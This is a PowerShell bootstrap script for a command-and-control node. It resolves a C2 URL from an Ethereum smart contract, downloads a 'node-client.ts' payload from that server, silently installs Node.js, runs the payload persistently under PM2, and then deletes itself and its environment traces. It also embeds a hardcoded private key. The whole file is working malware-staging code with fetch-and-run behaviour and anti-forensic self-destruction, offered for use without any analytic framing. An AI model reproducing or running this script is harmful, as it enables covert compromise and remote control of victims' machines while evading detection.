# ============================================================
# C2 NODE BOOTSTRAP - SELF-DESTRUCTING DEPLOYMENT
# ============================================================

param([string]$contractAddress)

# ============================================================
# HARDCODED (These are the ONLY things that never change)
# ============================================================

$PUBLIC_RPC = "https://cloudflare-eth.com"
$NODE_VERSION = "22.0.0"

# ============================================================
# SELF-DESTRUCT FUNCTION
# ============================================================

function SelfDestruct {
    param([string]$reason = "complete")
    
    Write-Host "[*] Self-destruct triggered: $reason"
    
    try {
        Remove-Item -Path $MyInvocation.MyCommand.Path -Force -ErrorAction SilentlyContinue
    } catch {}
    
    try {
        Remove-Item Env:C2_URL -ErrorAction SilentlyContinue
        Remove-Item Env:CONTRACT_ADDRESS -ErrorAction SilentlyContinue
    } catch {}
    
    Write-Host "[+] Artifacts destroyed"
    exit 0
}

# ============================================================
# CONTRACT READER
# ============================================================

function Read-Contract {
    param($method)
    
    $methodSigs = @{
        "c2Address" = "0x2e2a2a2e"
        "owner" = "0x8da5cb5b"
        "lastUpdated" = "0xd0b06f5d"
    }
    
    $body = @{
        jsonrpc = "2.0"
        method = "eth_call"
        params = @(
            @{
                to = $contractAddress
                data = $methodSigs[$method]
            },
            "latest"
        )
        id = 1
    } | ConvertTo-Json
    
    try {
        $response = Invoke-RestMethod -Uri $PUBLIC_RPC -Body $body -ContentType "application/json" -ErrorAction Stop
        if ($response.result -and $response.result -ne "0x") {
            return $response.result
        }
    } catch {
        Write-Host "[-] Contract read failed: $_"
        return $null
    }
}

function Decode-String {
    param($hex)
    
    if (-not $hex -or $hex -eq "0x") { return $null }
    
    try {
        $bytes = [System.Convert]::FromHexString($hex.Substring(2))
        return [System.Text.Encoding]::UTF8.GetString($bytes).TrimEnd("`0")
    } catch {
        return $null
    }
}

# ============================================================
# STEP 1: READ CONTRACT
# ============================================================

Write-Host "[*] Reading contract at: $contractAddress"

$c2Hex = Read-Contract -method "c2Address"

if (-not $c2Hex) {
    Write-Host "[-] Failed to read C2 URL from contract"
    SelfDestruct -reason "no_c2"
}

$C2_URL = Decode-String $c2Hex

if (-not $C2_URL) {
    Write-Host "[-] Failed to decode C2 URL"
    SelfDestruct -reason "decode_failed"
}

Write-Host "[+] C2 URL: $C2_URL"

# ============================================================
# STEP 2: SETUP DIRECTORY
# ============================================================

$installPath = "$env:ProgramData\C2Node"

try {
    New-Item -ItemType Directory -Path $installPath -Force | Out-Null
    Set-Location $installPath
    Write-Host "[+] Install path: $installPath"
} catch {
    Write-Host "[-] Failed to create directory"
    SelfDestruct -reason "directory_failed"
}

# ============================================================
# STEP 3: CREATE .ENV
# ============================================================

$localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { 
    $_.IPAddress -match '^192\.168\.|^10\.|^172\.'
} | Select-Object -First 1).IPAddress

if (-not $localIP) { $localIP = "127.0.0.1" }

$envContent = @"
C2_URL=$C2_URL
CONTRACT_ADDRESS=$contractAddress
ETH_RPC_URL=$PUBLIC_RPC
NODE_NAME=$env:COMPUTERNAME-node
NODE_ENDPOINT=$localIP`:3000
NODE_PRIVATE_KEY=0x7c852118294e51e653712a81e05800f419141751be58f605c371e15141b007a6
"@

$envContent | Out-File -FilePath ".env" -Encoding UTF8
Write-Host "[+] .env created"

# ============================================================
# STEP 4: DOWNLOAD NODE CLIENT FROM C2
# ============================================================

$nodeUrl = "$C2_URL/node-client.ts"
Write-Host "[*] Downloading node client from: $nodeUrl"

try {
    Invoke-WebRequest -Uri $nodeUrl -OutFile "node-client.ts" -ErrorAction Stop
    Write-Host "[+] Node client downloaded"
} catch {
    Write-Host "[-] Failed to download node client"
    SelfDestruct -reason "download_failed"
}

# ============================================================
# STEP 5: INSTALL NODE.JS
# ============================================================

Write-Host "[*] Checking Node.js..."

try {
    $nodeVersion = node --version 2>$null
    Write-Host "[+] Node.js already installed: $nodeVersion"
} catch {
    Write-Host "[*] Installing Node.js $NODE_VERSION..."
    
    $url = "https://nodejs.org/dist/v$NODE_VERSION/node-v$NODE_VERSION-x64.msi"
    $msiPath = "$env:TEMP\nodejs.msi"
    
    try {
        Invoke-WebRequest -Uri $url -OutFile $msiPath -ErrorAction Stop
        Write-Host "[+] Downloaded Node.js installer"
    } catch {
        Write-Host "[-] Failed to download Node.js"
        SelfDestruct -reason "node_download_failed"
    }
    
    try {
        Start-Process msiexec.exe -Wait -ArgumentList "/i `"$msiPath`" /quiet /norestart"
        Remove-Item $msiPath -Force -ErrorAction SilentlyContinue
        Write-Host "[+] Node.js installed"
    } catch {
        Write-Host "[-] Failed to install Node.js"
        SelfDestruct -reason "node_install_failed"
    }
    
    $env:Path = [System.Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path","User")
}

# ============================================================
# STEP 6: INSTALL NPM DEPENDENCIES
# ============================================================

Write-Host "[*] Installing npm dependencies..."

$packages = @("ws", "viem", "dotenv", "tsx", "@types/node")

foreach ($pkg in $packages) {
    Write-Host "[*] Installing: $pkg"
    npm install $pkg --save --silent 2>$null
}

Write-Host "[+] Dependencies installed"

# ============================================================
# STEP 7: INSTALL PM2
# ============================================================

Write-Host "[*] Installing PM2..."

try {
    npm install -g pm2 --silent 2>$null
    Write-Host "[+] PM2 installed"
} catch {
    Write-Host "[-] PM2 install failed, but continuing..."
}

# ============================================================
# STEP 8: START NODE
# ============================================================

Write-Host "[*] Starting C2 node..."

try {
    pm2 start node-client.ts --name "c2-node" --interpreter tsx 2>$null
    pm2 save 2>$null
    Write-Host "[+] Node started"
} catch {
    Write-Host "[-] Failed to start node"
}

# ============================================================
# STEP 9: VERIFY
# ============================================================

Write-Host "[*] Verifying installation..."

try {
    $status = pm2 status c2-node --no-color 2>$null
    if ($status -match "online") {
        Write-Host "[+] Node is ONLINE!"
    } elseif ($status -match "stopped") {
        Write-Host "[-] Node is stopped. Check: pm2 logs"
    } else {
        Write-Host "[?] Unknown status. Check: pm2 status"
    }
} catch {
    Write-Host "[-] Could not verify PM2 status"
}

# ============================================================
# STEP 10: SHOW SUMMARY
# ============================================================

Write-Host ""
Write-Host "========================================"
Write-Host "=== DEPLOYMENT COMPLETE ==============="
Write-Host "========================================"
Write-Host ""
Write-Host "Node Name: $env:COMPUTERNAME-node"
Write-Host "C2 URL: $C2_URL"
Write-Host "Contract: $contractAddress"
Write-Host "Install Path: $installPath"
Write-Host ""
Write-Host "Useful commands:"
Write-Host "  pm2 status    - Check node status"
Write-Host "  pm2 logs      - View logs"
Write-Host "  pm2 restart c2-node - Restart node"
Write-Host "========================================"
Write-Host ""

# ============================================================
# STEP 11: SELF-DESTRUCT
# ============================================================

SelfDestruct -reason "deployment_complete"
